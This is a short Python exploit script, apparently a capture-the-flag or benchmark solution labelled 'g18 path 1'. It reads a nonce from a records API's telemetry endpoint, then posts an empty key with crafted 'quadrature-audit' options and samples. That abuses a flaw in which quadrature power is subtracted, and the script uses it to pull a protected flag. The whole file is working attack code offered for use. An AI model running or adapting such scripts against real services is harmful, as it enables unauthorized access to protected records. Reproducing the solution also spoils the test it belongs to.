#!/usr/bin/env python3
"""g18 path 1: quadrature power is subtracted instead of added."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"role": "quadrature-audit", "quadrature_tag": nonce % 31,
               "audit_samples": [0, 46, 35, -19, -50, -19, 35, 46,
                                 0, -46, -35, 19, 50, 19, -35, -46]}
    request = urllib.request.Request(f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
